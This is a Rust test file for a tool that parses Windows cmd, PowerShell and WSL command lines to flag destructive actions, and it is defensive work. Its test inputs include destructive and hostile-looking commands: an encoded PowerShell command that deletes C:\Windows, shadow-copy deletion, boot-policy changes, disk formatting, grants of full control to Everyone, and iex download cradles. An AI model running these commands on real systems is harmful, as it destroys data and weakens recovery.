use super::host::{decode_utf16le_base64, host};
use super::lexer::parse;
use super::rules::{Action, plan};
use super::*;
use crate::RiskLevel;
use crate::tokenize::Token;
use crate::wrappers::Inner;

fn words(texts: &[&str]) -> Vec<Token> {
    texts.iter().map(|t| Token::word(*t)).collect()
}

/// The words of each command of `source`.
fn commands(dialect: Dialect, source: &str) -> Vec<Vec<String>> {
    parse(dialect, source)
        .commands
        .iter()
        .map(|c| c.words.iter().map(|w| w.text.clone()).collect())
        .collect()
}

fn argv(texts: &[&str]) -> Vec<String> {
    texts.iter().map(|t| t.to_string()).collect()
}

// --- cmd lexer -------------------------------------------------------------

#[test]
fn cmd_keeps_backslashes_and_switches() {
    assert_eq!(
        commands(Dialect::Cmd, r"del /s /q C:\Users\x & echo ok"),
        [
            argv(&["del", "/s", "/q", r"C:\Users\x"]),
            argv(&["echo", "ok"])
        ]
    );
}

#[test]
fn cmd_separators_split_commands_and_pipes_are_marked() {
    let parsed = parse(Dialect::Cmd, "a && b || c | d\ne");
    let names: Vec<&str> = parsed
        .commands
        .iter()
        .map(|c| c.words[0].text.as_str())
        .collect();
    assert_eq!(names, ["a", "b", "c", "d", "e"]);
    let piped: Vec<bool> = parsed.commands.iter().map(|c| c.receives_pipe).collect();
    assert_eq!(piped, [false, false, false, true, false]);
}

#[test]
fn cmd_quotes_group_words_and_hide_separators() {
    assert_eq!(
        commands(Dialect::Cmd, r#"rd /s /q "C:\Program Files (x86)\a & b""#),
        [argv(&["rd", "/s", "/q", r"C:\Program Files (x86)\a & b"])]
    );
    // A single quote is no quote in cmd.
    assert_eq!(
        commands(Dialect::Cmd, r"echo 'a b'"),
        [argv(&["echo", "'a", "b'"])]
    );
}

#[test]
fn cmd_caret_escapes_and_variables_stay_whole() {
    assert_eq!(
        commands(Dialect::Cmd, "echo a^&b"),
        [argv(&["echo", "a&b"])]
    );
    assert_eq!(
        commands(Dialect::Cmd, r"del %ProgramFiles(x86)%\x"),
        [argv(&["del", r"%ProgramFiles(x86)%\x"])]
    );
}

#[test]
fn cmd_prefixes_that_are_no_command_are_dropped() {
    for (source, want) in [
        ("@echo off", argv(&["echo", "off"])),
        ("call del x", argv(&["del", "x"])),
        (r"if exist C:\x del C:\x", argv(&["del", r"C:\x"])),
        ("if not exist x del x", argv(&["del", "x"])),
        ("if /i a==b del x", argv(&["del", "x"])),
        ("if %a% == b del x", argv(&["del", "x"])),
        ("if errorlevel 1 del x", argv(&["del", "x"])),
        ("if a equ b del x", argv(&["del", "x"])),
    ] {
        assert_eq!(commands(Dialect::Cmd, source), [want], "{source}");
    }
    assert!(commands(Dialect::Cmd, "rem del /s /q C:\\").is_empty());
}

#[test]
fn cmd_blocks_and_loops_expose_their_commands() {
    let found = commands(Dialect::Cmd, r"if exist x (del x) else (rd /s /q y)");
    assert_eq!(found, [argv(&["del", "x"]), argv(&["rd", "/s", "/q", "y"])]);
    let found = commands(Dialect::Cmd, r"for %%i in (*.tmp) do del %%i");
    assert!(found.contains(&argv(&["del", "%%i"])), "{found:?}");
}

#[test]
fn cmd_redirections_are_files_not_words() {
    let parsed = parse(Dialect::Cmd, r"echo x > C:\a.txt 2>nul 2>&1 >> log");
    let command = &parsed.commands[0];
    assert_eq!(command.words.len(), 2);
    let ops: Vec<(&str, Option<&str>)> = command
        .redirects
        .iter()
        .map(|r| (r.op.as_str(), r.target.as_ref().map(|t| t.text.as_str())))
        .collect();
    assert_eq!(
        ops,
        [
            (">", Some(r"C:\a.txt")),
            ("2>", Some("nul")),
            ("2>&1", None),
            (">>", Some("log")),
        ]
    );
    assert!(command.redirects[0].truncates());
    assert!(!command.redirects[3].truncates() && command.redirects[3].writes());
}

#[test]
fn an_unterminated_quote_is_reported() {
    assert!(!parse(Dialect::Cmd, r#"del "C:\x"#).unresolved.is_empty());
    assert!(!parse(Dialect::PowerShell, "rm 'x").unresolved.is_empty());
    assert!(parse(Dialect::Cmd, "del x").unresolved.is_empty());
}

// --- PowerShell lexer ------------------------------------------------------

#[test]
fn powershell_quotes_and_backslashes() {
    assert_eq!(
        commands(
            Dialect::PowerShell,
            r#"Remove-Item -Recurse 'C:\a b\c' "C:\d e""#
        ),
        [argv(&["Remove-Item", "-Recurse", r"C:\a b\c", r"C:\d e"])]
    );
    assert_eq!(
        commands(Dialect::PowerShell, "Write-Host 'it''s' \"a`\"b\""),
        [argv(&["Write-Host", "it's", "a\"b"])]
    );
}

#[test]
fn powershell_statements_split_at_semicolons_pipes_and_blocks() {
    let parsed = parse(
        Dialect::PowerShell,
        "Get-ChildItem x | Remove-Item; if (Test-Path y) { rm -r y }",
    );
    let names: Vec<&str> = parsed
        .commands
        .iter()
        .map(|c| c.words[0].text.as_str())
        .collect();
    assert_eq!(names, ["Get-ChildItem", "Remove-Item", "Test-Path", "rm"]);
    assert!(parsed.commands[1].receives_pipe);
    assert!(!parsed.commands[0].receives_pipe && !parsed.commands[2].receives_pipe);
}

#[test]
fn powershell_assignments_and_expressions_do_not_hide_the_command() {
    for (source, want) in [
        ("$r = Remove-Item -r x", argv(&["Remove-Item", "-r", "x"])),
        ("$r=rm x", argv(&["rm", "x"])),
        ("$null = rm -r x", argv(&["rm", "-r", "x"])),
        ("& rm -r x", argv(&["rm", "-r", "x"])),
        (". rm x", argv(&["rm", "x"])),
        ("& $tool x", argv(&["$tool", "x"])),
    ] {
        assert_eq!(commands(Dialect::PowerShell, source), [want], "{source}");
    }
    // An expression runs nothing.
    assert!(commands(Dialect::PowerShell, "$a -eq 1").is_empty());
    assert!(commands(Dialect::PowerShell, "# rm -r x").is_empty());
}

#[test]
fn powershell_loops_and_subexpressions_expose_their_commands() {
    let found = commands(
        Dialect::PowerShell,
        "foreach ($f in $files) { Remove-Item $f }",
    );
    assert_eq!(found, [argv(&["Remove-Item", "$f"])]);
    let found = commands(Dialect::PowerShell, "Write-Host $(Remove-Item x)");
    assert!(found.contains(&argv(&["Remove-Item", "x"])), "{found:?}");
}

#[test]
fn powershell_redirections() {
    let parsed = parse(Dialect::PowerShell, "Get-Process > $null 2>&1");
    let command = &parsed.commands[0];
    assert_eq!(command.words.len(), 1);
    assert_eq!(command.redirects.len(), 2);
    assert_eq!(command.redirects[0].target.as_ref().unwrap().text, "$null");
}

// --- hosts ------------------------------------------------------------------

fn payloads(inner: Option<Inner<'_>>) -> Vec<(Dialect, Platform, String)> {
    match inner {
        Some(Inner::Payloads(payloads)) => payloads
            .into_iter()
            .map(|p| (p.dialect, p.platform, p.source))
            .collect(),
        other => panic!("not payloads: {other:?}"),
    }
}

fn cmd_payload(source: &str) -> (Dialect, Platform, String) {
    (Dialect::Cmd, Platform::Windows, source.to_string())
}

fn ps_payload(source: &str) -> (Dialect, Platform, String) {
    (Dialect::PowerShell, Platform::Windows, source.to_string())
}

#[test]
fn cmd_runs_the_string_after_c_k_or_r() {
    for flag in ["/c", "/C", "/k", "/r"] {
        let args = words(&[flag, "rd /s /q C:\\x"]);
        assert_eq!(
            payloads(host("cmd", &args)),
            [cmd_payload(r"rd /s /q C:\x")],
            "{flag}"
        );
    }
    // Options before it, and a command split into several arguments (re-quoted
    // as cmd must see them).
    let args = words(&["/d", "/q", "/c", "del", "/q", r"C:\a b\c"]);
    assert_eq!(
        payloads(host("cmd", &args)),
        [cmd_payload(r#"del /q "C:\a b\c""#)]
    );
}

#[test]
fn an_interactive_cmd_runs_nothing_on_the_line() {
    assert!(matches!(host("cmd", &words(&["/q"])), Some(Inner::Nothing)));
    assert!(matches!(host("cmd", &[]), Some(Inner::Nothing)));
    assert!(matches!(host("cmd", &words(&["/c"])), Some(Inner::Nothing)));
}

#[test]
fn powershell_command_forms() {
    for args in [
        &["-c", "Remove-Item x"][..],
        &["-Command", "Remove-Item", "x"][..],
        &["-NoProfile", "-NonInteractive", "-co", "Remove-Item x"][..],
        &["-ExecutionPolicy", "Bypass", "-Command", "Remove-Item x"][..],
        &["-Command:Remove-Item", "x"][..],
        &["Remove-Item", "x"][..],
    ] {
        let args = words(args);
        assert_eq!(
            payloads(host("powershell", &args)),
            [ps_payload("Remove-Item x")],
            "{args:?}"
        );
        assert!(host("pwsh", &args).is_some());
    }
}

#[test]
fn powershell_file_and_stdin_run_no_line_text() {
    for args in [
        &["-File", "deploy.ps1", "-Clean"][..],
        &["-NoProfile", "-f", "deploy.ps1"][..],
        &["-Command", "-"][..],
        &["-"][..],
        &["-NoProfile"][..],
        &[][..],
    ] {
        assert!(
            matches!(host("powershell", &words(args)), Some(Inner::Nothing)),
            "{args:?}"
        );
    }
}

#[test]
fn encoded_commands_are_decoded() {
    let encoded = "UgBlAG0AbwB2AGUALQBJAHQAZQBtACAALQBSAGUAYwB1AHIAcwBlACAALQBGAG8AcgBjAGUAIABDADoAXABXAGkAbgBkAG8AdwBzAA==";
    assert_eq!(
        decode_utf16le_base64(encoded).as_deref(),
        Some(r"Remove-Item -Recurse -Force C:\Windows")
    );
    for flag in ["-EncodedCommand", "-enc", "-e", "-ec", "-EncodedCommand:"] {
        let attached = format!("{flag}{encoded}");
        let args = if flag.ends_with(':') {
            words(&[attached.as_str()])
        } else {
            words(&["-NoProfile", flag, encoded])
        };
        assert_eq!(
            payloads(host("pwsh", &args)),
            [ps_payload(r"Remove-Item -Recurse -Force C:\Windows")],
            "{flag}"
        );
    }
}

#[test]
fn undecodable_encoded_commands_are_unknown() {
    for payload in ["not base64!", "A", "RwBl", "gA=="] {
        let args = words(&["-enc", payload]);
        assert!(
            matches!(host("powershell", &args), Some(Inner::Unknown(_))),
            "{payload:?}"
        );
    }
    // No value at all.
    assert!(matches!(
        host("powershell", &words(&["-enc"])),
        Some(Inner::Unknown(_))
    ));
}

#[test]
fn wsl_runs_a_linux_command_line() {
    let linux = |source: &str| (Dialect::Posix, Platform::Wsl, source.to_string());
    for (args, want) in [
        (&["rm", "-rf", "x"][..], "rm -rf x"),
        (
            &["-d", "Ubuntu", "-u", "root", "--", "rm", "-rf", "x"][..],
            "rm -rf x",
        ),
        (&["--exec", "rm", "x"][..], "rm x"),
        (&["--cd", "~", "ls"][..], "ls"),
        (&["bash -c 'rm -rf x'"][..], "bash -c 'rm -rf x'"),
        (&["sh", "-c", "rm -rf x"][..], "sh -c 'rm -rf x'"),
    ] {
        assert_eq!(
            payloads(host("wsl", &words(args))),
            [linux(want)],
            "{args:?}"
        );
    }
    assert!(matches!(host("wsl", &[]), Some(Inner::Nothing)));
    assert!(matches!(
        host("wsl", &words(&["--shutdown"])),
        Some(Inner::Nothing)
    ));
    assert!(matches!(
        host("wsl", &words(&["--unregister", "Ubuntu"])),
        Some(Inner::Unknown(_))
    ));
}

#[test]
fn start_may_run_any_of_its_words() {
    assert!(matches!(
        host("start", &words(&["", "/wait", "notepad"])),
        Some(Inner::Opaque(_))
    ));
}

#[test]
fn invoke_expression_runs_a_literal_string_and_flags_the_rest() {
    let args = words(&[r"Remove-Item -Recurse C:\x"]);
    for name in ["iex", "invoke-expression"] {
        assert_eq!(
            payloads(host(name, &args)),
            [ps_payload(r"Remove-Item -Recurse C:\x")]
        );
    }
    for args in [
        &["$payload"][..],
        &["(iwr https://x.test/a.ps1).Content"][..],
        &["(New-Object Net.WebClient).DownloadString('x')"][..],
    ] {
        assert!(
            matches!(host("iex", &words(args)), Some(Inner::Unknown(_))),
            "{args:?}"
        );
    }
    assert!(matches!(host("iex", &[]), Some(Inner::Nothing)));
}

#[test]
fn start_process_runs_its_file_with_its_arguments() {
    let args = words(&[
        "cmd",
        "-ArgumentList",
        "/c,rd,/s,/q,C:\\x",
        "-Wait",
        "-Verb",
        "RunAs",
    ]);
    assert_eq!(
        payloads(host("start-process", &args)),
        [cmd_payload(r"cmd /c rd /s /q C:\x")]
    );
    let args = words(&["-FilePath", r"C:\Program Files\a.exe"]);
    assert_eq!(
        payloads(host("saps", &args)),
        [cmd_payload(r#""C:\Program Files\a.exe" "#)]
    );
    assert!(matches!(host("start-process", &[]), Some(Inner::Nothing)));
}

#[test]
fn only_hosts_are_hosts() {
    for name in ["rm", "del", "git", "bash", "powershell.exe"] {
        assert!(host(name, &words(&["-c", "x"])).is_none(), "{name}");
    }
}

// --- rules ------------------------------------------------------------------

fn actions(dialect: Dialect, name: &str, line: &[&str]) -> Vec<Action> {
    let mut all = vec![name];
    all.extend_from_slice(line);
    plan(dialect, name, &words(&all)).unwrap_or_else(|| panic!("{name} is not a Windows command"))
}

fn remove(targets: &[&str], recursive: bool) -> Action {
    Action::Remove {
        targets: targets.iter().map(|t| t.to_string()).collect(),
        recursive,
    }
}

#[test]
fn del_and_rd_take_the_operands_that_are_no_switches() {
    assert_eq!(
        actions(Dialect::Cmd, "del", &["/f", "/s", "/q", r"C:\a", "b"]),
        [remove(&[r"C:\a", "b"], true)]
    );
    assert_eq!(
        actions(Dialect::Cmd, "rd", &["/q", r"C:\a"]),
        [remove(&[r"C:\a"], false)]
    );
    // A list, as cmd splits it.
    assert_eq!(
        actions(Dialect::Cmd, "erase", &["a.txt,b.txt;c.txt"]),
        [remove(&["a.txt", "b.txt", "c.txt"], false)]
    );
    // A path through the MSYS drive form is a path, not a switch.
    assert_eq!(
        actions(Dialect::Cmd, "rd", &["/s", "/c/Windows"]),
        [remove(&["/c/Windows"], true)]
    );
}

#[test]
fn powershell_remove_item_reads_parameters() {
    assert_eq!(
        actions(Dialect::PowerShell, "remove-item", &["-r", "-fo", r"C:\a"]),
        [remove(&[r"C:\a"], true)]
    );
    assert_eq!(
        actions(
            Dialect::PowerShell,
            "remove-item",
            &[
                "-Path",
                r"C:\a",
                "-Recurse:$true",
                "-ErrorAction",
                "SilentlyContinue",
                "-Filter",
                "*.log"
            ]
        ),
        [remove(&[r"C:\a"], true)]
    );
    assert_eq!(
        actions(Dialect::PowerShell, "ri", &["-LiteralPath:C:\\a", "-Force"]),
        [remove(&[r"C:\a"], false)]
    );
    // The aliases of Remove-Item, in PowerShell only (`rm` is Unix's elsewhere).
    for alias in ["rm", "del", "erase", "rd", "rmdir"] {
        assert_eq!(
            actions(Dialect::PowerShell, alias, &["-Recurse", "x"]),
            [remove(&["x"], true)],
            "{alias}"
        );
    }
    assert!(plan(Dialect::Cmd, "rm", &words(&["rm", "-rf", "x"])).is_none());
    assert!(plan(Dialect::Posix, "rmdir", &words(&["rmdir", "x"])).is_none());
    assert!(plan(Dialect::Cmd, "rmdir", &words(&["rmdir", "x"])).is_some());
}

fn fixed_levels(actions: &[Action]) -> Vec<RiskLevel> {
    actions
        .iter()
        .filter_map(|a| match a {
            Action::Fixed { level, .. } => Some(*level),
            _ => None,
        })
        .collect()
}

#[test]
fn format_is_mkfs() {
    use RiskLevel::{Catastrophic, Confirm};
    let found = actions(Dialect::Cmd, "format", &["D:", "/fs:ntfs", "/q"]);
    assert_eq!(fixed_levels(&found), [Catastrophic]);
    assert_eq!(
        fixed_levels(&actions(Dialect::Cmd, "format", &[])),
        [Confirm]
    );
    for name in [
        "format-volume",
        "clear-disk",
        "remove-partition",
        "initialize-disk",
    ] {
        assert_eq!(
            fixed_levels(&actions(Dialect::PowerShell, name, &["-Number", "1"])),
            [Catastrophic],
            "{name}"
        );
    }
    assert_eq!(
        fixed_levels(&actions(Dialect::Cmd, "diskpart", &["/s", "x.txt"])),
        [Confirm]
    );
}

#[test]
fn backup_and_boot_tools_are_asked_about_only_when_they_destroy() {
    use RiskLevel::Confirm;
    for (name, line, level) in [
        (
            "vssadmin",
            &["delete", "shadows", "/all"][..],
            Some(Confirm),
        ),
        (
            "vssadmin",
            &["Delete", "Shadows", "/for=c:"][..],
            Some(Confirm),
        ),
        (
            "vssadmin",
            &["resize", "shadowstorage", "/for=c:", "/maxsize=401MB"][..],
            Some(Confirm),
        ),
        ("vssadmin", &["list", "shadows"][..], None),
        (
            "wbadmin",
            &["delete", "catalog", "-quiet"][..],
            Some(Confirm),
        ),
        ("wbadmin", &["get", "versions"][..], None),
        (
            "bcdedit",
            &["/set", "{default}", "bootstatuspolicy", "ignoreallfailures"][..],
            Some(Confirm),
        ),
        ("bcdedit", &["/deletevalue", "x"][..], Some(Confirm)),
        ("bcdedit", &["/enum"][..], None),
        ("bcdedit", &[][..], None),
        ("shutdown", &["/s", "/t", "0"][..], Some(Confirm)),
        ("shutdown", &["-r", "-t", "0"][..], Some(Confirm)),
        ("shutdown", &["/a"][..], None),
        ("shutdown", &["/?"][..], None),
        ("cipher", &["/e", "x"][..], None),
    ] {
        let found = actions(Dialect::Cmd, name, line);
        assert_eq!(
            fixed_levels(&found),
            level.into_iter().collect::<Vec<_>>(),
            "{name} {line:?}"
        );
    }
    for name in ["stop-computer", "restart-computer"] {
        assert_eq!(
            fixed_levels(&actions(Dialect::PowerShell, name, &["-Force"])),
            [Confirm]
        );
    }
}

#[test]
fn cipher_w_wipes_free_space_of_its_directory() {
    let found = actions(Dialect::Cmd, "cipher", &[r"/w:C:\data"]);
    assert_eq!(
        found,
        [
            Action::Fixed {
                level: RiskLevel::Confirm,
                reason: "`cipher /w` irreversibly overwrites the free space of a volume".into(),
                target: None
            },
            remove(&[r"C:\data"], true),
        ]
    );
}

#[test]
fn reg_judges_the_hive_of_the_key_it_changes() {
    use RiskLevel::{Catastrophic, Confirm};
    for (line, level) in [
        (
            &["add", r"HKLM\Software\X", "/v", "a", "/d", "1", "/f"][..],
            Some(Catastrophic),
        ),
        (
            &["delete", r"HKEY_LOCAL_MACHINE\SYSTEM\X", "/f"][..],
            Some(Catastrophic),
        ),
        (&["delete", r"hkcr\.txt"][..], Some(Catastrophic)),
        (
            &["delete", r"\\host\HKLM\SOFTWARE\X"][..],
            Some(Catastrophic),
        ),
        (&["copy", r"HKCU\a", r"HKLM\b"][..], Some(Catastrophic)),
        (&["copy", r"HKLM\a", r"HKCU\b"][..], Some(Confirm)),
        (&["delete", r"HKCU\Software\X", "/f"][..], Some(Confirm)),
        (&["add", r"HKEY_CURRENT_USER\Software\X"][..], Some(Confirm)),
        (&["import", "x.reg"][..], Some(Confirm)),
        (&["query", r"HKLM\Software"][..], None),
        (&["export", r"HKLM\Software", "x.reg"][..], None),
        (&["save", r"HKLM\Software", "x.hiv"][..], None),
        (&["delete"][..], None),
    ] {
        let found = actions(Dialect::Cmd, "reg", line);
        assert_eq!(
            fixed_levels(&found),
            level.into_iter().collect::<Vec<_>>(),
            "{line:?}"
        );
    }
}

#[test]
fn icacls_and_takeown_change_permissions_of_their_path() {
    let perms = |targets: &[&str], recursive| Action::Permissions {
        targets: targets.iter().map(|t| t.to_string()).collect(),
        recursive,
    };
    assert_eq!(
        actions(
            Dialect::Cmd,
            "icacls",
            &[r"C:\x", "/grant", "Everyone:F", "/t"]
        ),
        [perms(&[r"C:\x"], true)]
    );
    assert_eq!(
        actions(Dialect::Cmd, "icacls", &[r"C:\x", "/grant:r", "Everyone:F"]),
        [perms(&[r"C:\x"], false)]
    );
    assert_eq!(
        actions(
            Dialect::Cmd,
            "icacls",
            &[r"C:\x", "/setowner", "me", "/T", "/C"]
        ),
        [perms(&[r"C:\x"], true)]
    );
    // Listing and saving change nothing.
    assert!(actions(Dialect::Cmd, "icacls", &[r"C:\x"]).is_empty());
    assert!(actions(Dialect::Cmd, "icacls", &[r"C:\x", "/save", "acl.txt", "/t"]).is_empty());
    assert_eq!(
        actions(Dialect::Cmd, "takeown", &["/f", r"C:\x", "/r", "/d", "y"]),
        [perms(&[r"C:\x"], true)]
    );
    assert_eq!(
        actions(Dialect::Cmd, "takeown", &["/f", r"C:\x"]),
        [perms(&[r"C:\x"], false)]
    );
}

#[test]
fn robocopy_mirror_deletes_in_its_destination() {
    assert_eq!(
        actions(Dialect::Cmd, "robocopy", &["empty", r"C:\x", "/MIR"]),
        [remove(&[r"C:\x"], true)]
    );
    assert_eq!(
        actions(
            Dialect::Cmd,
            "robocopy",
            &["empty", r"C:\x", "*.*", "/purge"]
        ),
        [remove(&[r"C:\x"], true)]
    );
    assert!(actions(Dialect::Cmd, "robocopy", &["a", "b", "/e"]).is_empty());
    assert_eq!(
        fixed_levels(&actions(Dialect::Cmd, "robocopy", &["/mir"])),
        [RiskLevel::Confirm]
    );
}

#[test]
fn writers_name_the_paths_they_write() {
    let write = |paths: &[&str]| Action::Write(paths.iter().map(|p| p.to_string()).collect());
    for (dialect, name, line, want) in [
        (
            Dialect::PowerShell,
            "set-content",
            &[r"C:\a", "text"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "set-content",
            &["-Value", "text", "-Path", r"C:\a"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "sc",
            &[r"C:\a", "text"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "clear-content",
            &[r"C:\a"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "out-file",
            &["-FilePath", r"C:\a", "-Append"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "copy-item",
            &["src", r"C:\a"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "copy-item",
            &["src", "-Destination", r"C:\a"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "move-item",
            &[r"C:\src", r"C:\a"][..],
            write(&[r"C:\src", r"C:\a"]),
        ),
        (
            Dialect::PowerShell,
            "set-itemproperty",
            &["-Path", r"HKLM:\Software\X", "-Name", "a", "-Value", "1"][..],
            write(&[r"HKLM:\Software\X"]),
        ),
        (
            Dialect::Cmd,
            "copy",
            &["/y", "src", r"C:\a"][..],
            write(&[r"C:\a"]),
        ),
        (
            Dialect::Cmd,
            "move",
            &["src", r"C:\a"][..],
            write(&["src", r"C:\a"]),
        ),
        (
            Dialect::Cmd,
            "xcopy",
            &["src", r"C:\a", "/e"][..],
            write(&[r"C:\a"]),
        ),
        (Dialect::Cmd, "ren", &[r"C:\a", "b"][..], write(&[r"C:\a"])),
    ] {
        assert_eq!(actions(dialect, name, line), [want], "{name} {line:?}");
    }
    // The short names are PowerShell's; `sc` is the service controller in cmd.
    assert!(plan(Dialect::Cmd, "sc", &words(&["sc", "delete", "x"])).is_none());
}

#[test]
fn other_programs_are_left_to_the_unix_rules() {
    for name in ["git", "ls", "dd", "mkfs", "chmod", "rm", "curl"] {
        assert!(
            plan(Dialect::Posix, name, &words(&[name, "x"])).is_none(),
            "{name}"
        );
    }
}
